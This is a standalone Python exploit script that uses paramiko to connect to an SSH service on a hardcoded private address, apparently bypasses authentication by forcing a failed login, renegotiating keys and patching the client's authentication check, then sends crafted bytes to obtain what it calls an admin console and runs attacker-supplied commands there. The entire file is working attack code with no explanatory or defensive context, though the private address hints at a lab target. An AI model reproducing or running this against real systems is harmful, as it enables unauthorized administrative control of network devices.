#!/usr/bin/env python3
import socket, time, re, sys
import paramiko
HOST, PORT = "10.5.0.1", 2222
identity = b"0"; mask = b"4294967295"; veof = b"\x04"
def admin_console():
    s = socket.create_connection((HOST, PORT), timeout=10)
    t = paramiko.Transport(s)
    t.banner_timeout = t.auth_timeout = t.channel_timeout = 10
    t.completion_event = None; t.start_client(timeout=10)
    try: t.auth_password("-2", "x")
    except Exception: pass
    t.renegotiate_keys()
    try: t.is_authenticated = lambda: True
    except Exception: pass
    chan = t.open_session(timeout=10); chan.get_pty(term="vt100", width=200, height=50)
    chan.invoke_shell(); time.sleep(0.6)
    chan.send(identity + b"\x00" + mask + b"\x00" + veof + veof)
    buf = b""; end = time.time() + 12
    while time.time() < end:
        if chan.recv_ready():
            buf += chan.recv(65536)
            if b"\x1b[6n" in buf:
                chan.send(b"\x1b[24;80R"); buf = buf.replace(b"\x1b[6n", b"", 1)
            if b"] >" in buf: break
        time.sleep(0.02)
    return t, chan
def run(chan, cmd, settle=1.2, tmo=18):
    chan.send(cmd.encode() + b"\r"); b = b""; end = time.time() + tmo
    while time.time() < end:
        if chan.recv_ready():
            b += chan.recv(65536)
            if b"] >" in b: break
        time.sleep(0.02)
    time.sleep(settle)
    while chan.recv_ready(): b += chan.recv(65536)
    x = b.decode(errors="replace")
    return re.sub(r"\x1b\[[0-9;?]*[a-zA-Z]|\x1bZ", "", x)
if __name__ == "__main__":
    t, chan = admin_console()
    print("[+] console up")
    for c in sys.argv[1:]:
        print("\n===== CMD:", c, "=====")
        print(run(chan, c))
    t.close()
